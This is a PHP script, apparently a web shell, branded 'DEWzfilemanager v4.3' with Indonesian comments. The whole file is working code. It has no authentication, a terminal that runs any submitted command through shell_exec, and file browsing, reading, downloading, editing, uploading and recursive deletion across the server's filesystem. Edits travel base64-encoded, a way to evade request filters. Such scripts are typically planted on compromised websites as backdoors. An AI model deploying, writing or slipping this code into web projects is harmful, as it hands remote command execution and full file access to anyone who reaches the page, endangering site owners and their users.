<?php
/**
 * DEWzfilemanager v4.3 - Complete Bug-Free Edition (Fixed)
 */

// Menentukan direktori aktif secara aman
if (isset($_GET['p']) && !empty($_GET['p'])) {
    $dir = realpath($_GET['p']);
    if ($dir === false) {
        $dir = __DIR__; // Fallback ke folder tempat skrip berada jika path tidak valid
    }
} else {
    $dir = __DIR__;
}

$msg = '';
$terminal_output = '';
$last_command = '';

// Perbaikan Fitur Buat File Baru
if (isset($_POST['new_file_name']) && trim($_POST['new_file_name']) !== '') {
    $clean_name = basename(trim($_POST['new_file_name']));
    $new_file_path = $dir . DIRECTORY_SEPARATOR . $clean_name;
    
    if (!file_exists($new_file_path)) {
        // Menggunakan touch() untuk pembuatan file kosong yang lebih andal di berbagai OS
        if (@touch($new_file_path)) {
            $msg = "<div class='alert success'>✔️ File baru '<b>" . htmlspecialchars($clean_name) . "</b>' berhasil dibuat.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal membuat file baru. Periksa izin akses (permission) folder.</div>";
        }
    } else {
        $msg = "<div class='alert warning'>⚠️ File sudah ada.</div>";
    }
}

// Fitur Buat Folder Baru (Directory)
if (isset($_POST['new_dir_name']) && trim($_POST['new_dir_name']) !== '') {
    $new_dir_path = $dir . DIRECTORY_SEPARATOR . basename(trim($_POST['new_dir_name']));
    if (!file_exists($new_dir_path)) {
        if (@mkdir($new_dir_path, 0755, true)) {
            $msg = "<div class='alert success'>✔️ Folder baru berhasil dibuat.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal membuat folder baru.</div>";
        }
    } else {
        $msg = "<div class='alert warning'>⚠️ Folder sudah ada.</div>";
    }
}

// Perbaikan Fitur Upload File
if (isset($_FILES['f_upload']) && $_FILES['f_upload']['error'] === UPLOAD_ERR_OK) {
    $clean_upload_name = basename($_FILES['f_upload']['name']);
    $dest = $dir . DIRECTORY_SEPARATOR . $clean_upload_name;
    
    if (move_uploaded_file($_FILES['f_upload']['tmp_name'], $dest)) {
        $msg = "<div class='alert success'>✔️ Sukses mengunggah file '<b>" . htmlspecialchars($clean_upload_name) . "</b>'.</div>";
    } else {
        $msg = "<div class='alert danger'>❌ Gagal memindahkan file yang diunggah. Pastikan folder tujuan dapat ditulis (writable).</div>";
    }
} elseif (isset($_FILES['f_upload']) && $_FILES['f_upload']['error'] !== UPLOAD_ERR_NO_FILE) {
    // Menangkap error upload dari konfigurasi php.ini (misal: ukuran terlalu besar)
    $msg = "<div class='alert danger'>❌ Error Upload: Kode error " . $_FILES['f_upload']['error'] . ". Cek batas ukuran upload server Anda.</div>";
}

// Fitur Terminal
if (isset($_POST['cmd_input']) && !empty($_POST['cmd_input'])) {
    $last_command = $_POST['cmd_input'];
    if (function_exists('shell_exec')) {
        $terminal_output = shell_exec("cd " . escapeshellarg($dir) . " && " . $last_command . " 2>&1");
    } else {
        $terminal_output = "shell_exec() dinonaktifkan di server.";
    }
}

// Fitur Rename Instan
if (isset($_GET['old_name']) && isset($_GET['new_name'])) {
    $old_p = realpath($dir . DIRECTORY_SEPARATOR . $_GET['old_name']);
    $new_p = $dir . DIRECTORY_SEPARATOR . basename($_GET['new_name']);
    if ($old_p !== false && !empty($_GET['new_name'])) {
        if (rename($old_p, $new_p)) {
            $msg = "<div class='alert success'>✔️ Nama berhasil diubah.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal mengubah nama.</div>";
        }
    }
}

// Fitur Simpan Edit File
if (isset($_POST['e_path']) && isset($_POST['e_content_b64'])) {
    $target = realpath($_POST['e_path']);
    if ($target !== false && is_file($target)) {
        $decoded_content = base64_decode($_POST['e_content_b64']);
        if (file_put_contents($target, $decoded_content) !== false) {
            $msg = "<div class='alert success'>✔️ Perubahan file berhasil disimpan.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal menyimpan perubahan file.</div>";
        }
    }
}

// Fitur Hapus File atau Folder
if (isset($_GET['del'])) {
    $del_path = realpath($_GET['del']);
    if ($del_path !== false && strpos($del_path, $dir) === 0) {
        if (is_dir($del_path)) {
            $delete_directory = function($target_dir) use (&$delete_directory) {
                $files = array_diff(scandir($target_dir), array('.', '..'));
                foreach ($files as $file) {
                    (is_dir("$target_dir/$file")) ? $delete_directory("$target_dir/$file") : unlink("$target_dir/$file");
                }
                return rmdir($target_dir);
            };
            $delete_directory($del_path);
            $msg = "<div class='alert danger'>🗑️ Folder berhasil dihapus.</div>";
        } else if (is_file($del_path)) {
            unlink($del_path);
            $msg = "<div class='alert danger'>🗑️ File berhasil dihapus.</div>";
        }
    }
}

// Fitur Unduh File
if (isset($_GET['dl'])) {
    $dl_p = realpath($_GET['dl']);
    if ($dl_p !== false && is_file($dl_p)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($dl_p).'"');
        readfile($dl_p);
        exit;
    }
}

// Membaca isi direktori secara aman
$raw_items = is_dir($dir) ? array_diff(scandir($dir), array('.', '..')) : array();
$folders = array(); $files = array();
foreach ($raw_items as $item) { 
    (is_dir($dir . DIRECTORY_SEPARATOR . $item)) ? $folders[] = $item : $files[] = $item; 
}
$items = array_merge($folders, $files);

$crumbs = explode(DIRECTORY_SEPARATOR, $dir);
$accumulated_path = ''; $breadcrumb_links = array();
foreach ($crumbs as $crumb) {
    if ($crumb === '' && $accumulated_path !== '') continue;
    if ($accumulated_path === '') {
        $accumulated_path = $crumb === '' ? DIRECTORY_SEPARATOR : $crumb;
    } else {
        $accumulated_path .= DIRECTORY_SEPARATOR . $crumb;
    }
    $breadcrumb_links[] = '<a href="?p=' . urlencode($accumulated_path) . '">' . htmlspecialchars($crumb === '' ? '/' : $crumb) . '</a>';
}
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>DEWzfilemanager</title>
    <style>
        body { font-family: monospace; background: #121212; color: #aaa; margin: 20px; font-size: 13px; }
        a { color: #5cc8ff; text-decoration: none; }
        a:hover { text-decoration: underline; }
        table { width: 100%; border-collapse: collapse; margin-top: 15px; }
        th, td { padding: 6px 10px; text-align: left; border: 1px solid #333; }
        th { background: #222; color: #fff; }
        tr:hover td { background: #1a1a1a; }
        .card { border: 1px solid #333; padding: 10px; margin-bottom: 15px; background: #181818; }
        .creation-container { display: flex; flex-wrap: wrap; gap: 15px; }
        .creation-box { flex: 1; min-width: 200px; }
        input[type="text"], input[type="file"] { background: #222; border: 1px solid #444; color: #fff; padding: 4px; font-family: monospace; font-size: 12px; }
        input[type="submit"] { background: #444; color: #fff; border: 1px solid #555; padding: 4px 8px; cursor: pointer; font-family: monospace; }
        input[type="submit"]:hover { background: #555; }
        .btn-delete { color: #ff6b6b; }
        .alert { padding: 10px; margin-bottom: 15px; border: 1px solid #333; font-weight: bold; }
        .success { color: #4af626; background: #132513; }
        .danger { color: #ff6b6b; background: #2d1616; }
        .warning { color: #ffb74d; background: #2d2216; }
        pre { background: #000; color: #39ff14; padding: 10px; border: 1px solid #333; font-size: 12px; white-space: pre-wrap; }
        .modal-overlay { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.8); display: flex; justify-content: center; align-items: center; z-index: 9999; }
        .modal-box { background: #1c1c1c; border: 1px solid #444; padding: 20px; width: 80%; max-width: 700px; }
        .modal-box.modal-small { max-width: 450px; }
        .modal-title { font-weight: bold; margin-bottom: 15px; color: #fff; border-bottom: 1px solid #333; padding-bottom: 5px; }
        .modal-footer { display: flex; justify-content: flex-end; gap: 10px; margin-top: 15px; }
        .btn-cancel { background: #333; color: #fff; padding: 4px 8px; }
    </style>
    <script>
        function prepareB64Data(form) {
            var plainText = form.elements['e_content_plain'].value;
            var utf8Bytes = encodeURIComponent(plainText).replace(/%([0-9A-F]{2})/g, function(match, p1) {
                return String.fromCharCode('0x' + p1);
            });
            form.elements['e_content_b64'].value = btoa(utf8Bytes);
            form.elements['e_content_plain'].value = "";
            return true;
        }
    </script>
</head>

<body>

<h3>DEWz FileManager v4.3 (Fixed)</h3>

<!-- BARIS NAVIGASI UTAMA -->
<div class="card">
    <a href="<?php echo htmlspecialchars(basename($_SERVER['PHP_SELF'])); ?>" style="color: #4af626; font-weight: bold;">Home</a> 
    <?php if(!empty($breadcrumb_links)) echo ' <span style="color: #888;">/</span> ' . implode(' <span style="color: #888;">/</span> ', $breadcrumb_links); ?>
</div>

<?php if (!empty($msg)) echo $msg; ?>

<div class="card creation-container">
    <div class="creation-box">
        <h4>[+] File</h4>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>">
            <input type="text" name="new_file_name" placeholder="nama file.txt" required>
            <input type="submit" value="Create">
        </form>
    </div>
    <div class="creation-box">
        <h4>[+] Folder</h4>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>">
            <input type="text" name="new_dir_name" placeholder="nama folder" required>
            <input type="submit" value="Create">
        </form>
    </div>
    <div class="creation-box">
        <h4>[^] Upload</h4>
        <form method="post" enctype="multipart/form-data" action="?p=<?php echo urlencode($dir); ?>">
            <input type="file" name="f_upload" required style="max-width:100%;">
            <br><input type="submit" value="Upload" style="margin-top:5px;">
        </form>
    </div>
    <div class="creation-box" style="flex: 1.5; min-width: 250px; border-left: 1px solid #333; padding-left: 10px;">
        <h4>[$] Terminal</h4>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>">
            <input type="text" name="cmd_input" placeholder="command" style="width: 60%;" value="<?php echo htmlspecialchars($last_command); ?>" required>
            <input type="submit" value="Execute">
        </form>
    </div>
</div>

<!-- PANEL OUTPUT TERMINAL -->
<?php if (!empty($terminal_output)): ?>
<div class="card" style="background:#000;">
    <b>Terminal Output:</b>
    <pre><?php echo htmlspecialchars($terminal_output); ?></pre>
</div>
<?php endif; ?>

<!-- TABEL UTAMA STRUKTUR MINIMALIS -->
<table>
    <tr>
        <th>Name</th>
        <th>Type</th>
        <th>Size</th>
        <th>Permission</th>
        <th>Actions</th>
    </tr>
    <?php foreach ($items as $item): 
        $path = $dir . DIRECTORY_SEPARATOR . $item;
        $is_d = is_dir($path);
        $type = $is_d ? 'Folder' : 'File';
        $size = $is_d ? '-' : sprintf("%.2f KB", @filesize($path) / 1024);
        $perms = substr(sprintf('%o', @fileperms($path)), -4);
    ?>
    <tr>
        <td>
            <?php if ($is_d): ?>
                <a href="?p=<?php echo urlencode($path); ?>" style="font-weight:bold; color:#ffb74d;"><?php echo htmlspecialchars($item); ?></a>
            <?php else: ?>
                <span style="color:#fff;"><?php echo htmlspecialchars($item); ?></span>
            <?php endif; ?>
        </td>
        <td><?php echo $type; ?></td>
        <td><?php echo $size; ?></td>
        <td><span style="color: #4af626;"><?php echo $perms; ?></span></td>
        <td>
            <?php if (!$is_d): ?>
                <a href="?p=<?php echo urlencode($dir); ?>&view=<?php echo urlencode($path); ?>">View</a> |
                <a href="?p=<?php echo urlencode($dir); ?>&edit=<?php echo urlencode($path); ?>">Edit</a> |
                <a href="?dl=<?php echo urlencode($path); ?>">Download</a> |
            <?php endif; ?>
            <a href="?p=<?php echo urlencode($dir); ?>&rename_view=<?php echo urlencode($item); ?>">Rename</a> |
            <a href="?p=<?php echo urlencode($dir); ?>&delete_view=<?php echo urlencode($item); ?>&target_path=<?php echo urlencode($path); ?>" class="btn-delete">Delete</a>
        </td>
    </tr>
    <?php endforeach; ?>
</table>

<?php if (isset($_GET['rename_view'])): $target_rename = $_GET['rename_view']; ?>
<div class="modal-overlay">
    <div class="modal-box modal-small">
        <div class="modal-title">Rename Objek</div>
        <form method="get" action="">
            <input type="hidden" name="p" value="<?php echo htmlspecialchars($dir); ?>">
            <input type="hidden" name="old_name" value="<?php echo htmlspecialchars($target_rename); ?>">
            <p>Nama Lama: <code><?php echo htmlspecialchars($target_rename); ?></code></p>
            <input type="text" name="new_name" value="<?php echo htmlspecialchars($target_rename); ?>" style="width: 95%;" required autofocus>
            <div class="modal-footer">
                <input type="submit" value="Rename">
                <a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Batal</a>
            </div>
        </form>
    </div>
</div>
<?php endif; ?>

<?php if (isset($_GET['delete_view']) && isset($_GET['target_path'])): $del_name = $_GET['delete_view']; $del_target_path = $_GET['target_path']; ?>
<div class="modal-overlay">
    <div class="modal-box modal-small">
        <div class="modal-title">Konfirmasi Penghapusan</div>
        <p>Hapus permanen: <code><?php echo htmlspecialchars($del_name); ?></code>?</p>
        <div class="modal-footer">
            <a href="?p=<?php echo urlencode($dir); ?>&del=<?php echo urlencode($del_target_path); ?>" style="background:#a1260d; color:#fff; padding:4px 8px;">Ya, Hapus</a>
            <a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Batal</a>
        </div>
    </div>
</div>
<?php endif; ?>

<?php if (isset($_GET['view'])): $v_target = realpath($_GET['view']); if ($v_target !== false && is_file($v_target)): $v_content = file_get_contents($v_target); ?>
<div class="modal-overlay">
    <div class="modal-box">
        <div class="modal-title">Viewing: <?php echo htmlspecialchars(basename($v_target)); ?></div>
        <textarea readonly rows="22" style="width:98%; font-family: monospace; background:#111; color:#aaa; padding:5px; resize: vertical;"><?php echo htmlspecialchars($v_content); ?></textarea>
        <div class="modal-footer"><a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Tutup</a></div>
    </div>
</div>
<?php endif; endif; ?>

<?php if (isset($_GET['edit'])): $e_target = realpath($_GET['edit']); if ($e_target !== false && is_file($e_target)): $content = file_get_contents($e_target); ?>
<div class="modal-overlay">
    <div class="modal-box">
        <div class="modal-title">Editing: <?php echo htmlspecialchars(basename($e_target)); ?></div>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>" onsubmit="return prepareB64Data(this);">
            <input type="hidden" name="e_path" value="<?php echo htmlspecialchars($e_target); ?>">
            <input type="hidden" name="e_content_b64" value="">
            <textarea name="e_content_plain" rows="22" style="width:98%; font-family: monospace; background:#111; color:#fff; padding:5px; resize: vertical;"><?php echo htmlspecialchars($content); ?></textarea>
            <div class="modal-footer">
                <input type="submit" value="Simpan Perubahan">
                <a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Batal</a>
            </div>
        </form>
    </div>
</div>
<?php endif; endif; ?>

</body>
</html>
